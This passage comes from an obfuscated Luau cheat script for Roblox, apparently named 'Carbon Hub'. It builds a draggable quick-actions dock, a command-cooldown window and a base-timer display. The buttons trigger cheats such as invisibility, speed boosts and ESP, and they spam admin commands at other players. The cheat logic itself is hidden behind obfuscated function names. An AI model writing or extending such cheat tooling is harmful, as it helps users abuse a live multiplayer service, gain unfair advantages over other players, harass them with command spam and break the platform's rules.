          if persistState then
            persistState()
          end
          if v_1435.Visible then
            fn_525()
            state2.asRefresh()
          end
        end))
        local flag_105 = false
        local function fn_527()
          if flag_105 or not running2 or not v_1435.Parent then
            return
          end
          flag_105 = true
          task.delay(0.75, function()
            flag_105 = false
            if running2 and v_1435.Parent and v_1435.Visible then
              fn_525()
              state2.asRefresh()
            end
          end)
        end
        trackConnection2(players2.PlayerAdded:Connect(function(p_796)
          v_1441[p_796] = nil
          fn_527()
        end))
        trackConnection2(players2.PlayerRemoving:Connect(function(p_797)
          v_1441[p_797] = true
          fn_527()
        end))
      end
      fn_528()
      local function fn_531()
        local v_1459, v_1460 = fn_511("Command Cooldowns", 210)
        state2.cmdCdWin = v_1459
        local tbl_197 = {}
        local flag_106 = false
        local function fn_529()
          if flag_106 then
            return
          end
          flag_106 = true
          for _, el_274 in ipairs(state2.cmdList) do
            local pnl_70 = makeUI(
              "Frame",
              { Size = UDim2.new(1, 0, 0, 26), BorderSizePixel = 0, Parent = v_1460 }
            )
            bindColor(pnl_70, "BackgroundColor3", "Inset")
            roundCorners(pnl_70, 8)
            addBorder(pnl_70, 1)
            addPadding(pnl_70, 9, 7, 0, 0)
            makeUI("TextLabel", {
              BackgroundTransparency = 1,
              Size = UDim2.new(0.6, 0, 1, 0),
              Font = CarbonTheme.FontMed,
              Text = el_274,
              TextColor3 = CarbonTheme.Text,
              TextSize = 11,
              TextXAlignment = Enum.TextXAlignment.Left,
              Parent = pnl_70,
            })
            local statusPill = makeUI("Frame", {
              AnchorPoint = Vector2.new(1, 0.5),
              Position = UDim2.new(1, 0, 0.5, 0),
              Size = UDim2.fromOffset(52, 18),
              BorderSizePixel = 0,
              Parent = pnl_70,
            })
            bindColor(statusPill, "BackgroundColor3", "Base")
            roundCorners(statusPill, 5)
            addBorder(statusPill, 1)
            tbl_197[el_274] = makeUI("TextLabel", {
              Size = UDim2.fromScale(1, 1),
              BackgroundTransparency = 1,
              Font = CarbonTheme.FontBold,
              Text = "READY",
              TextColor3 = Color3.fromRGB(96, 214, 144),
              TextSize = 10,
              TextXAlignment = Enum.TextXAlignment.Center,
              Parent = statusPill,
            })
          end
        end
        local function fn_530()
          if not v_1459.Visible then
            return
          end
          for k_82, el_275 in pairs(tbl_197) do
            local v_1461 = actions._cf273(k_82)
            if v_1461 > 0 then
              el_275.Text = math.ceil(v_1461) .. "s"
              el_275.TextColor3 = Color3.fromRGB(235, 95, 95)
            else
              el_275.Text = "READY"
              el_275.TextColor3 = Color3.fromRGB(0, 200, 0)
            end
          end
        end
        state2.cmdCdRefresh = fn_530
        v_1459.Visible = settings.cmdCooldownsOpen
        if v_1459.Visible then
          fn_529()
        end
        trackConnection2(v_1459:GetPropertyChangedSignal("Visible"):Connect(function()
          settings.cmdCooldownsOpen = v_1459.Visible
          if state2.cmdCdToggle then
            state2.cmdCdToggle:Set(v_1459.Visible, false)
          end
          if persistState then
            persistState()
          end
          if v_1459.Visible then
            fn_529()
          end
          fn_530()
        end))
        task.spawn(function()
          while running2 do
            if v_1459.Visible then
              fn_530()
            end
            task.wait(0.1)
          end
        end)
      end
      fn_531()
    end
    trackConnection2(userInputService3.InputBegan:Connect(function(input21, p_798)
      if p_798 or flag_19 or isBindingKey or input21.UserInputType ~= Enum.UserInputType.Keyboard then
        return
      end
      carbonState._inHotkey = true
      for idx_80 = 1, #tbl_37 do
        local v_1462 = tbl_37[idx_80]
        if v_1462.key == input21.KeyCode then
          pcall(v_1462.fn)
        end
      end
      carbonState._inHotkey = false
    end))
    local function fn_546()
      local str_61 = "table"
      local v_1463 = type(tbl_35.pillKeys) == str_61 and tbl_35.pillKeys or {}
      local function fn_544()
        local touchEnabled = userInputService3.TouchEnabled
        local tbl_198 = {
          {
            name = "Self Ragdoll",
            fn = function()
              actions._cf277()
            end,
          },
          {
            name = "Instant Reset",
            fn = function()
              actions._cf255()
            end,
          },
          {
            name = "Leave",
            fn = function()
              local function fn_532()
                localPlayer:Kick("Left...")
                task.wait(0.2)
                game:Shutdown()
              end
              fn_532()
            end,
          },
          {
            name = "Ragdoll Tech",
            fn = function()
              actions.ragdollAction()
            end,
          },
          {
            name = "Flash + Invis",
            fn = function()
              actions._cf246()
            end,
          },
          {
            name = "Carpet Speed",
            cfg = "CarpetOn",
            ref = "carpetToggle",
            set = function(p_799)
              if p_799 then
                if settings._0b0b102fa328 and localPlayer2:GetAttribute("Stealing") == nil then
                  actions._cf242()
                end
              else
                actions._cf252()
              end
            end,
          },
          {
            name = "Spam 1",
            fn = function()
              actions.adminDispatch(settings.spam1Cmds, 1)
            end,
          },
          {
            name = "Spam 2",
            fn = function()
              actions.adminDispatch(settings.spam2Cmds, 1)
            end,
          },
        }
        if type(settings.actionsShown) ~= "table" then
          settings.actionsShown = {}
        end
        local tbl_199 = {}
        for _, el_276 in ipairs(tbl_198) do
          if el_276.cfg and not el_276.fn then
            el_276.fn = function()
              carbonState._cfgHotkeyAt = carbonState._cfgHotkeyAt or {}
              local now = os.clock()
              if carbonState._inHotkey and now - (carbonState._cfgHotkeyAt[el_276.cfg] or 0) < 0.05 then
                return
              end
              if carbonState._inHotkey then
                carbonState._cfgHotkeyAt[el_276.cfg] = now
              end
              local v_1464 = not settings[v_334.key(el_276.cfg)]
              settings[v_334.key(el_276.cfg)] = v_1464
              if el_276.ref and state2[el_276.ref] then
                local function fn_533()
                  state2[el_276.ref]:Set(v_1464, false)
                end
                fn_533()
              elseif CarbonUI and CarbonUI.ApplyLiveConfig then
                pcall(function()
                  CarbonUI:ApplyLiveConfig({ [el_276.cfg] = v_1464 }, true)
                end)
              end
              if el_276.set then
                el_276.set(v_1464)
              end
              if persistState then
                persistState()
              end
            end
          end
          if type(settings.actionsShown[el_276.name]) ~= "boolean" then
            settings.actionsShown[el_276.name] = true
          end
          local binding7 = { key = nil, fn = el_276.fn, name = el_276.name }
          if v_1463[el_276.name] then
            local flag_107 = true
            local getName = function()
              return keyCodes[v_1463[el_276.name]]
            end
            local v_1465 = getName()
            if flag_107 and v_1465 then
              binding7.key = v_1465
            end
          end
          tbl_37[#tbl_37 + 1] = binding7
          tbl_199[el_276.name] = binding7
        end
        local str_62 = "table"
        if type(settings.actionsOrder) ~= str_62 then
          settings.actionsOrder = {}
        end
        local tbl_200 = {}
        local tbl_201 = {}
        local tbl_202 = {}
        for _, el_277 in ipairs(tbl_198) do
          tbl_200[el_277.name] = true
        end
        for _, el_278 in ipairs(settings.actionsOrder) do
          if tbl_200[el_278] and not tbl_201[el_278] then
            tbl_201[el_278] = true
            tbl_202[#tbl_202 + 1] = el_278
          end
        end
        for _, el_279 in ipairs(tbl_198) do
          if not tbl_201[el_279.name] then
            tbl_202[#tbl_202 + 1] = el_279.name
          end
        end
        settings.actionsOrder = tbl_202
        local tbl_203 = {}
        for _, el_280 in ipairs(tbl_198) do
          tbl_203[el_280.name] = el_280
        end
        local function fn_534()
          local tbl_204 = {}
          for _, el_281 in ipairs(settings.actionsOrder) do
            local v_1466 = tbl_203[el_281]
            if v_1466 then
              tbl_204[#tbl_204 + 1] = v_1466
            end
          end
          return tbl_204
        end
        local actions2 = tbl_35.Actions
        local flag_108 = type(actions2) == "table" and actions2[7] == 1 or false
        local pnl_71 = makeUI("Frame", {
        --// Floating Quick-Actions Dock
          Name = "CarbonHubActions",
          Position = UDim2.new(0.012, 0, 0.431, 0),
          Size = UDim2.new(0, 224, 0, 246),
          BorderSizePixel = 0,
          ClipsDescendants = true,
          ZIndex = touchEnabled and 2 or 1,
          Parent = v_1215,
        })
        bindColor(pnl_71, "BackgroundColor3", "Base")
        roundCorners(pnl_71, CarbonTheme.Corner)
        addBorder(pnl_71, 1.3, true)
        makeUI("UIPadding", {
          PaddingLeft = UDim.new(0, 8),
          PaddingRight = UDim.new(0, 8),
          PaddingTop = UDim.new(0, 7),
          PaddingBottom = UDim.new(0, 8),
          Parent = pnl_71,
        })
        tbl_36.Actions = pnl_71
        fn_101(pnl_71, actions2)
        if flag_108 then
          pnl_71:SetAttribute("CarbonHubManual", true)
        end
        local pnl_72 = makeUI("Frame", {
          Name = "ActionsDragHandle",
          Size = UDim2.new(1, 0, 0, 22),
          BorderSizePixel = 0,
          ZIndex = 3,
          Parent = pnl_71,
        })
        bindColor(pnl_72, "BackgroundColor3", "Raised")
        roundCorners(pnl_72, 7)
        addBorder(pnl_72, 1)
        styleAccentText(makeUI("TextLabel", {
          Size = UDim2.new(1, 0, 1, 0),
          BackgroundTransparency = 1,
          Text = "ACTIONS",
          Font = CarbonTheme.FontBold,
          TextColor3 = CarbonTheme.SubText,
          TextSize = 10,
          ZIndex = 3,
          Parent = pnl_72,
        }))
        makeDraggable(pnl_71, pnl_72)
        local scr_5 = makeUI("ScrollingFrame", {
          Name = "ActionsScroll",
          Position = UDim2.new(0, -2, 0, 26),
          Size = UDim2.new(1, 4, 1, -24),
          BackgroundTransparency = 1,
          BorderSizePixel = 0,
          ScrollBarThickness = touchEnabled and 0 or 3,
          ScrollingDirection = Enum.ScrollingDirection.Y,
          ScrollingEnabled = not touchEnabled,
          CanvasSize = touchEnabled and UDim2.fromScale(1, 1) or UDim2.new(),
          AutomaticCanvasSize = touchEnabled and Enum.AutomaticSize.None or Enum.AutomaticSize.Y,
          Parent = pnl_71,
        })
        addPadding(scr_5, 2, 2, 2, 2)
        local v_1467 = makeUI(
          "UIListLayout",
          { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder, Parent = scr_5 }
        )
        local tbl_205 = {}
        local tbl_206 = {}
        local name4 = nil
        local flag_109 = false
        local v_1468 = nil
        local v_1469 = nil
        local position55 = nil
        local flag_110 = nil
        local x4 = nil
        local v_1470 = nil
        local v_1471 = nil
        local v_1472 = nil
        local pnl_73 = nil
        local num_124 = 0
        local tbl_207 = {}
        local lbl_22 = nil
        local num_125 = 0
        local num_126 = 0
        local fn_535 = nil
        local fn_536 = nil
        local function fn_537()
          if pnl_73 and pnl_73.Parent then
            return pnl_73
          end
          pnl_73 = makeUI("Frame", {
            Size = UDim2.new(1, -8, 0, 2),
            Position = UDim2.new(0, 4, 0, 0),
            BorderSizePixel = 0,
            Visible = false,
            ZIndex = 20,
            Parent = pnl_71,
          })
          roundCorners(pnl_73, 1)
          bindColor(pnl_73, "BackgroundColor3", "Accent")
          return pnl_73
        end
        local function fn_538(p_800)
          local v_1473 = #tbl_207 + 1
          for idx_81 = 1, #tbl_207 do
            if p_800 < tbl_207[idx_81] then
              v_1473 = idx_81
              break
            end
          end
          return v_1473
        end
        local function fn_539(p_801)
          local num_127 = uiScale and uiScale.Scale or 1
          if num_127 <= 0 then
            num_127 = 1
          end
          table.clear(tbl_207)
          for _, el_282 in ipairs(tbl_205) do
            if el_282.Parent and el_282 ~= v_1468 then
              tbl_207[#tbl_207 + 1] = el_282.AbsolutePosition.Y + el_282.AbsoluteSize.Y / 2
            end
          end
          local v_1474 = fn_537()
          num_124 = fn_538(p_801.Y)
          local v_1475 = nil
          if #tbl_207 > 0 then
            local y6 = nil
            for _, el_283 in ipairs(tbl_205) do
              if el_283.Parent then
                y6 = el_283.AbsoluteSize.Y
                break
              else
                y6 = nil
              end
            end
            v_1475 = nil
            if y6 then
              if num_124 <= 1 then
                v_1475 = tbl_207[1] - y6 / 2 - 2
              else
                local num_128 = 2
                v_1475 = tbl_207[math.min(num_124 - 1, #tbl_207)] + y6 / 2 + num_128
              end
            end
          end
          if v_1475 then
            v_1474.Visible = true
            local y7 = scr_5.AbsolutePosition.Y
            v_1474.Position = UDim2.new(
              0,
              4,
              0,
              (
                math.clamp(
                  v_1475,
                  y7,
                  y7 + math.max(0, scr_5.AbsoluteSize.Y - 2 * num_127)
                ) - pnl_71.AbsolutePosition.Y
              )
                  / num_127
                - 6
            )
          else
            v_1474.Visible = false
          end
          if lbl_22 and lbl_22.Parent then
            smoothMove(
              lbl_22,
              UDim2.fromOffset(
                (p_801.X - v_1215.AbsolutePosition.X) / num_127 - num_125,
                (p_801.Y - v_1215.AbsolutePosition.Y) / num_127 - num_126
              )
            )
          end
        end
        local onU3getpropertychangedsignalabsolutesizeconnect = function()
          local v_1476 = #tbl_205
          if v_1476 == 0 then
            return
          end
          local num_129 = uiScale and uiScale.Scale or 1
          if num_129 <= 0 then
            num_129 = 1
          end
          local v_1477 = scr_5.AbsoluteSize.Y / num_129 - 4
          local v_1478 = touchEnabled and math.clamp(math.floor(v_1477 / v_1476 * 2), 0, 4) or 4
          v_1467.Padding = UDim.new(0, v_1478)
          local v_1479 = math.max(
            touchEnabled and 1 or 24,
            math.floor((v_1477 - (v_1476 - 1) * v_1478) / v_1476)
          )
          local v_1480 = touchEnabled
          if touchEnabled then
            local num_130 = 13
            v_1480 = math.clamp(math.floor(v_1479 * 0.47), 6, num_130)
          end
          v_1480 = v_1480 or math.clamp(math.floor(v_1479 * 0.47), 12, 28)
          for idx_82 = 1, v_1476 do
            local v_1481 = tbl_205[idx_82]
            if v_1481 and v_1481.Parent then
              v_1481.Size = UDim2.new(1, -4, 0, v_1479)
              v_1481.TextSize = v_1480
            end
          end
        end
        local function fn_540(num_131)
          if num_131 < 1 then
            num_131 = 1
          end
          local v_1482 = getViewport()
          if touchEnabled then
            return math.min(
              32 + num_131 * 24,
              math.max(1, (v_1482.Y - 16) / math.max(uiScale and uiScale.Scale or 1, 0.01))
            )
          end
          return math.min(32 + num_131 * 24, math.max(90, math.floor(v_1482.Y - 40)))
        end
        local onU2getpropertychangedsignalabsolutepositionconnect = function()
          if not touchEnabled or not pnl_71.Parent then
            return
          end
          local v_1483 = math.max(uiScale and uiScale.Scale or 1, 0.01)
          local v_1484 = getViewport()
          local v_1485 = 12 / v_1483
          local v_1486 = (v_1484.X < 500 and 80 or 8) / v_1483
          local v_1487 = math.max(1, (v_1484.X - 16) / v_1483)
          local v_1488 = math.max(1, v_1484.Y / v_1483 - v_1485 - v_1486)
          local v_1489 = math.clamp(pnl_71.Size.X.Offset, 1, v_1487)
          local v_1490 = math.clamp(
            flag_108 and pnl_71.Size.Y.Offset or fn_540(#tbl_205),
            flag_108 and 1 or math.min(62, v_1488),
            v_1488
          )
          pnl_71.Size = UDim2.fromOffset(v_1489, v_1490)
          local v_1491 = (pnl_71.AbsolutePosition - v_1215.AbsolutePosition) / v_1483
          local v_1492 = 8 / v_1483
          local v_1493 = math.clamp(v_1491.X, v_1492, math.max(v_1492, (v_1484.X - 8) / v_1483 - v_1489))
          local v_1494 = math.clamp(v_1491.Y, v_1485, math.max(v_1485, v_1484.Y / v_1483 - v_1486 - v_1490))
          if v_1493 ~= v_1491.X or v_1494 ~= v_1491.Y then
            pnl_71.Position = UDim2.fromOffset(v_1493, v_1494)
          end
          onU3getpropertychangedsignalabsolutesizeconnect()
        end
        local function fn_543()
          if v_1469 then
            fn_535(false)
          end
          for _, el_284 in ipairs(tbl_205) do
            local function fn_541()
              el_284:Destroy()
            end
            fn_541()
          end
          tbl_205 = {}
          tbl_206 = {}
          for k_83, el_285 in ipairs(fn_534()) do
            if settings.actionsShown[el_285.name] then
              local v_1495 = tbl_199[el_285.name]
              local function fn_542()
                local w9 = el_285.name
                if el_285.cfg then
                  w9 ..= ": " .. (settings[v_334.key(el_285.cfg)] and "ON" or "OFF")
                end
                return w9 .. (v_1495.key and "  [" .. v_1495.key.Name:sub(1, 4) .. "]" or "")
              end
              local btn_34 = makeUI("TextButton", {
                Size = UDim2.new(1, -4, 0, touchEnabled and 36 or 26),
                BorderSizePixel = 0,
                AutoButtonColor = false,
                Font = CarbonTheme.FontBold,
                Text = fn_542(),
                TextColor3 = CarbonTheme.Text,
                TextSize = 12,
                LayoutOrder = k_83,
                Parent = scr_5,
              })
              if touchEnabled then
                btn_34.TextTruncate = Enum.TextTruncate.AtEnd
              end
              btn_34:SetAttribute("AName", el_285.name)
              bindColor(btn_34, "BackgroundColor3", "Inset")
              roundCorners(btn_34, 9)
              addBorder(btn_34, 1)
              local actBar = makeUI("Frame", {
                AnchorPoint = Vector2.new(0, 0.5),
                Position = UDim2.new(0, 5, 0.5, 0),
                Size = UDim2.new(0, 3, 0.52, 0),
                BorderSizePixel = 0,
                Parent = btn_34,
              })
              bindColor(actBar, "BackgroundColor3", "Accent2")
              roundCorners(actBar, 999)
              trackConnection2(btn_34.MouseEnter:Connect(function()
                animate(btn_34, 0.1, { BackgroundColor3 = CarbonTheme.Hover })
              end))
              trackConnection2(btn_34.MouseLeave:Connect(function()
                animate(btn_34, 0.12, { BackgroundColor3 = CarbonTheme.Inset })
              end))
              trackConnection2(btn_34.Activated:Connect(function(w21)
                if pnl_71:GetAttribute("CarbonHubDragged") then
                  return
                end
                if v_1469 and (w21 ~= v_1469 or flag_109 or flag_110) then
                  return
                end
                if w21 == v_1471 and v_1472 then
                  return
                end
                el_285.fn()
                btn_34.Text = fn_542()
              end))
              trackConnection2(btn_34.InputBegan:Connect(function(w33)
                if v_1469 or state2.guiLocked then
                  return
                end
                if
                  w33.UserInputType == Enum.UserInputType.MouseButton1
                  or w33.UserInputType == Enum.UserInputType.Touch
                then
                  v_1469 = w33
                  position55 = w33.Position
                  local w2_1 = btn_34
                  name4 = el_285.name
                  v_1468 = w2_1
                  flag_109 = false
                  flag_110 = false
                  local w2_2 = w33.Position.Y
                  x4 = w33.Position.X
                  v_1470 = w2_2
                  if w33.UserInputType == Enum.UserInputType.Touch then
                    task.delay(0.3, function()
                      if v_1469 == w33 and not flag_110 and btn_34.Parent and pnl_71.Visible then
                        fn_536(position55)
                      end
                    end)
                  end
                end
              end))
              local flag_111 = false
              local v_1496 = nil
              trackConnection2(btn_34.MouseButton2Click:Connect(function()
                if flag_111 then
                  v_1496()
                  return
                end
                flag_111 = true
                flag_19 = true
                btn_34.Text = el_285.name .. "  [...]"
                v_1496 = listenForKey(function(x28, x29)
                  flag_111 = false
                  v_1496 = nil
                  if not x29 then
                    if x28 == nil then
                      v_1495.key = nil
                    else
                      v_1495.key = x28
                    end
                    if persistState then
                      persistState()
                    end
                  end
                  btn_34.Text = fn_542()
                  task.defer(function()
                    flag_19 = false
                  end)
                end)
              end))
              tbl_205[#tbl_205 + 1] = btn_34
              if el_285.cfg then
                tbl_206[#tbl_206 + 1] = { b = btn_34, lbl = fn_542 }
              end
            end
          end
          if not flag_108 then
            pnl_71.Size = UDim2.new(0, pnl_71.Size.X.Offset, 0, fn_540(#tbl_205))
          end
          onU3getpropertychangedsignalabsolutesizeconnect()
          onU2getpropertychangedsignalabsolutepositionconnect()
        end
        fn_535 = function(p_802)
          local v_1497 = name4
          local v_1498 = flag_109
          local v_1499 = v_1469
          local v_1500 = flag_109
          if not v_1498 then
            v_1500 = flag_110
          end
          v_1500 = v_1500 or p_802 == false
          v_1471 = v_1499
          v_1472 = v_1500
          v_1469 = nil
          name4 = nil
          scr_5.ScrollingEnabled = not touchEnabled
          if v_1468 and v_1468.Parent then
            v_1468.BackgroundTransparency = 0
          end
          v_1468 = nil
          if lbl_22 then
            activeDrags[lbl_22] = nil
            lbl_22:Destroy()
            lbl_22 = nil
          end
          if pnl_73 then
            pnl_73.Visible = false
          end
          if not (p_802 and v_1497 and v_1498) then
            return
          end
          local tbl_208 = {}
          local v_1501 = nil
          for _, el_286 in ipairs(tbl_205) do
            if el_286.Parent then
              local v_1502 = el_286:GetAttribute("AName")
              if v_1502 == v_1497 then
                v_1501 = #tbl_208 + 1
              else
                tbl_208[#tbl_208 + 1] = v_1502
              end
            end
          end
          local v_1503 = math.clamp(num_124, 1, #tbl_208 + 1)
          if v_1503 == v_1501 then
            return
          end
          local tbl_209 = {}
          for _, el_287 in ipairs(settings.actionsOrder) do
            if el_287 ~= v_1497 then
              tbl_209[#tbl_209 + 1] = el_287
            end
          end
          local v_1504 = v_1503 <= #tbl_208 and table.find(tbl_209, tbl_208[v_1503]) or nil
          if not v_1504 and #tbl_208 > 0 then
            local v_1505 = table.find(tbl_209, tbl_208[#tbl_208])
            if v_1505 then
              v_1504 = v_1505 + 1
            end
          end
          table.insert(tbl_209, v_1504 or #tbl_209 + 1, v_1497)
          settings.actionsOrder = tbl_209
          if persistState then
            persistState()
          end
          fn_543()
        end
        fn_536 = function(p_803)
          local v_1506 = flag_109
          local v_1507
          if flag_109 then
            v_1507 = v_1506
          else
            v_1507 = not v_1468
          end
          if v_1507 or not v_1468.Parent then
            return
          end
          flag_109 = true
          scr_5.ScrollingEnabled = false
          v_1468.BackgroundTransparency = 0.75
          local v_1508 = math.max(uiScale.Scale, 0.01)
          num_125 = (p_803.X - v_1468.AbsolutePosition.X) / v_1508
          num_126 = (p_803.Y - v_1468.AbsolutePosition.Y) / v_1508
          lbl_22 = makeUI("TextLabel", {
            Text = v_1468.Text,
            Font = CarbonTheme.FontBold,
            TextSize = v_1468.TextSize,
            TextColor3 = CarbonTheme.Text,
            Active = false,
            BackgroundColor3 = CarbonTheme.Hover,
            BorderSizePixel = 0,
            Size = UDim2.fromOffset(v_1468.AbsoluteSize.X / v_1508, v_1468.AbsoluteSize.Y / v_1508),
            ZIndex = 30,
            Parent = v_1215,
          })
          lbl_22.Position = UDim2.fromOffset(
            (p_803.X - v_1215.AbsolutePosition.X) / v_1508 - num_125,
            (p_803.Y - v_1215.AbsolutePosition.Y) / v_1508 - num_126
          )
          roundCorners(lbl_22, 8)
          addBorder(lbl_22, 1.4)
          fn_539(p_803)
        end
        trackConnection2(userInputService3.InputChanged:Connect(function(input22)
          if not v_1469 or not v_1468 or flag_110 then
            do
              return
            end
          end
          local v_1509 = input22 ~= v_1469
          if v_1509 then
            v_1509 = not (
              v_1469.UserInputType == Enum.UserInputType.MouseButton1
              and input22.UserInputType == Enum.UserInputType.MouseMovement
            )
          end
          if v_1509 then
            return
          end
          position55 = input22.Position
          local v_1510 = position55.X - x4
          local v_1511 = position55.Y - v_1470
          if not flag_109 then
            if v_1469.UserInputType == Enum.UserInputType.Touch then
              if 180 < v_1510 * v_1510 + v_1511 * v_1511 then
                flag_110 = true
              end
              return
            end
            if v_1510 * v_1510 + v_1511 * v_1511 < 36 then
              return
            end
            fn_536(position55)
            return
          end
          fn_539(position55)
        end))
        trackConnection2(userInputService3.InputEnded:Connect(function(input23)
          if input23 ~= v_1469 then
            return
          end
          if input23.UserInputType == Enum.UserInputType.Touch then
            position55 = input23.Position
          end
          if flag_109 then
            fn_539(position55)
          end
          fn_535(true)
        end))
        trackConnection2(pnl_71:GetPropertyChangedSignal("Visible"):Connect(function()
          if not pnl_71.Visible and v_1469 then
            fn_535(false)
          end
        end))
        trackConnection2(scr_5:GetPropertyChangedSignal("CanvasPosition"):Connect(function()
          if v_1469 and not flag_109 then
            flag_110 = true
          end
        end))
        fn_543()
        trackConnection2(
          scr_5
            :GetPropertyChangedSignal("AbsoluteSize")
            :Connect(onU3getpropertychangedsignalabsolutesizeconnect)
        )
        if touchEnabled then
          trackConnection2(
            pnl_71
              :GetPropertyChangedSignal("AbsolutePosition")
              :Connect(onU2getpropertychangedsignalabsolutepositionconnect)
          )
          trackConnection2(
            pnl_71
              :GetPropertyChangedSignal("Size")
              :Connect(onU2getpropertychangedsignalabsolutepositionconnect)
          )
          trackConnection2(
            uiRoot
              :GetPropertyChangedSignal("AbsoluteSize")
              :Connect(onU2getpropertychangedsignalabsolutepositionconnect)
          )
          task.defer(onU2getpropertychangedsignalabsolutepositionconnect)
        end
        local btn_35 = makeUI("TextButton", {
          Name = "ActionsResizeHandle",
          AnchorPoint = Vector2.new(1, 1),
          Position = UDim2.new(1, touchEnabled and 4 or 0, 1, touchEnabled and 6 or 0),
          Size = UDim2.fromOffset(8, 16),
          BackgroundTransparency = 1,
          BorderSizePixel = 0,
          AutoButtonColor = false,
          Active = true,
          Text = "",
          ZIndex = 8,
          Parent = pnl_71,
        })
        local pnl_74 = makeUI("Frame", {
          AnchorPoint = Vector2.new(1, 1),
          Position = UDim2.new(1, 0, 1, 0),
          Size = UDim2.fromOffset(12, 2),
          BorderSizePixel = 0,
          ZIndex = 8,
          Parent = btn_35,
        })
        bindColor(pnl_74, "BackgroundColor3", "SubText")
        roundCorners(pnl_74, 1)
        local pnl_75 = makeUI("Frame", {
          AnchorPoint = Vector2.new(1, 1),
          Position = UDim2.new(1, 0, 1, 0),
          Size = UDim2.fromOffset(2, 12),
          BorderSizePixel = 0,
          ZIndex = 8,
          Parent = btn_35,
        })
        bindColor(pnl_75, "BackgroundColor3", "SubText")
        roundCorners(pnl_75, 1)
        local v_1512 = nil
        local position56 = nil
        local absoluteSize10 = nil
        trackConnection2(btn_35.InputBegan:Connect(function(input24)
          if state2.guiLocked or v_1512 then
            return
          end
          if
            input24.UserInputType == Enum.UserInputType.MouseButton1
            or input24.UserInputType == Enum.UserInputType.Touch
          then
            v_1512 = input24
            position56 = input24.Position
            absoluteSize10 = pnl_71.AbsoluteSize
          end
        end))
        trackConnection2(userInputService3.InputEnded:Connect(function(p_804)
          if p_804 == v_1512 then
            v_1512 = nil
            if persistState then
              persistState()
            end
          end
        end))
        trackConnection2(userInputService3.InputChanged:Connect(function(input25)
          if not v_1512 then
            return
          end
          if
            input25 == v_1512
            or v_1512.UserInputType == Enum.UserInputType.MouseButton1
              and input25.UserInputType == Enum.UserInputType.MouseMovement
          then
            local scale8 = uiScale.Scale
            if scale8 <= 0 then
              scale8 = 1
            end
            local v_1513 = input25.Position - position56
            local v_1514 = math.clamp(absoluteSize10.X / scale8 + v_1513.X / scale8, 1, 4000)
            local v_1515 = math.clamp(absoluteSize10.Y / scale8 + v_1513.Y / scale8, 1, 4000)
            flag_108 = true
            pnl_71:SetAttribute("CarbonHubManual", true)
            pnl_71.Size = UDim2.fromOffset(math.floor(v_1514), math.floor(v_1515))
          end
        end))
        task.spawn(function()
          while running2 do
            task.wait(0.25)
            if pnl_71.Parent and pnl_71.Visible and not flag_19 then
              local startedAt32 = os.clock()
              for _, el_288 in ipairs(tbl_206) do
                local v_1516 = el_288.lbl()
                if el_288.b.Text ~= v_1516 then
                  el_288.b.Text = v_1516
                end
              end
              profiler:Measure("Actions UI", os.clock() - startedAt32, "sync")
            end
          end
        end)
        local v_1517 = v_1276:AddWindowToggle({ Text = "Actions" })
        if touchEnabled then
          v_1517:AddLabel("Hold a button to reorder. Resize from the bottom-right corner.")
        end
        for _, el_289 in ipairs(tbl_198) do
          v_1517:AddToggle({
            Text = el_289.name,
            Default = settings.actionsShown[el_289.name],
            Callback = function(p_805)
              settings.actionsShown[el_289.name] = p_805
              fn_543()
            end,
          })
        end
      end
      fn_544()
      task.spawn(function()
        if not localPlayer2.Character then
          localPlayer2.CharacterAdded:Wait()
        end
        task.wait(userInputService3.TouchEnabled and not userInputService3.MouseEnabled and 3 or 1)
        local function fn_545()
          CarbonUI:ApplyLiveConfig(v_334.export(settings), true)
        end
        fn_545()
        state2.booted = true
      end)
    end
    fn_546()
    local function fn_548()
      local pnl_76 = makeUI("Frame", {
        Position = UDim2.new(0, 14, 0, 220),
        Size = UDim2.new(0, 196, 0, 74),
        BorderSizePixel = 0,
        Visible = false,
        Parent = v_1215,
      })
      bindColor(pnl_76, "BackgroundColor3", "Raised")
      roundCorners(pnl_76, 8)
      addBorder(pnl_76, 1.4)
      tbl_36["Base Timers"] = pnl_76
      fn_101(pnl_76, tbl_35["Base Timers"])
      makeDraggable(pnl_76, pnl_76)
      local lbl_23 = makeUI("TextLabel", {
        Position = UDim2.new(0, 9, 0, 5),
        Size = UDim2.new(1, -18, 0, 16),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = "MY BASE",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 11,
        TextXAlignment = Enum.TextXAlignment.Left,
        Parent = pnl_76,
      })
      local tbl_210 = {}
      for idx_83 = 1, 3 do
        tbl_210[idx_83] = makeUI("TextLabel", {
          Position = UDim2.new(0, 9, 0, 8 + idx_83 * 16),
          Size = UDim2.new(1, -18, 0, 16),
          BackgroundTransparency = 1,
          Font = CarbonTheme.FontBold,
          Text = "",
          TextColor3 = CarbonTheme.Text,
          TextSize = 13,
          TextXAlignment = Enum.TextXAlignment.Left,
          Visible = false,
          Parent = pnl_76,
        })
      end
      local lbl_24 = makeUI("TextLabel", {
        Position = UDim2.new(0, 7, 0, 22),
        Size = UDim2.new(1, -18, 0, 26),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = "",
        TextColor3 = CarbonTheme.Text,
        TextSize = 20,
        TextXAlignment = Enum.TextXAlignment.Left,
        Visible = false,
        Parent = pnl_76,
      })
      local function fn_547(p_810)
        if p_810 == 3 then
          return state2.timerOpen
        end
        if p_810 == 2 then
          return actions._cf195(CarbonTheme.Accent, state2.espFallback1)
        end
        return actions._cf195(CarbonTheme.Accent2, state2.espFallback2)
      end
      state2.timerHudPush = function()
        if
          not (settings.baseESP and settings.baseTimerESP and settings._98af604c9cf5) or settings.quickHide
        then
          if pnl_76.Visible then
            pnl_76.Visible = false
          end
          return
        end
        local tbl_211 = {}
        for _, el_290 in ipairs(state2.baseTimerCache) do
          if el_290.mine then
            tbl_211[#tbl_211 + 1] = el_290
          end
        end
        if #tbl_211 == 0 then
          if lbl_24.Visible then
            lbl_24.Visible = false
          end
          for idx_84 = 1, 3 do
            if tbl_210[idx_84].Visible then
              tbl_210[idx_84].Visible = false
            end
          end
          if lbl_23.Text ~= "MY BASE" then
            lbl_23.Text = "MY BASE"
          end
          if lbl_24.Text ~= "no base" then
            lbl_24.Text = "no base"
            lbl_24.TextColor3 = CarbonTheme.SubText
          end
          lbl_24.Visible = true
          pnl_76.Size = UDim2.new(pnl_76.Size.X.Scale, pnl_76.Size.X.Offset, 0, 56)
          if not pnl_76.Visible then
            pnl_76.Visible = true
          end
          return
        end
        local flag_112 = true
        for idx_85 = 2, #tbl_211 do
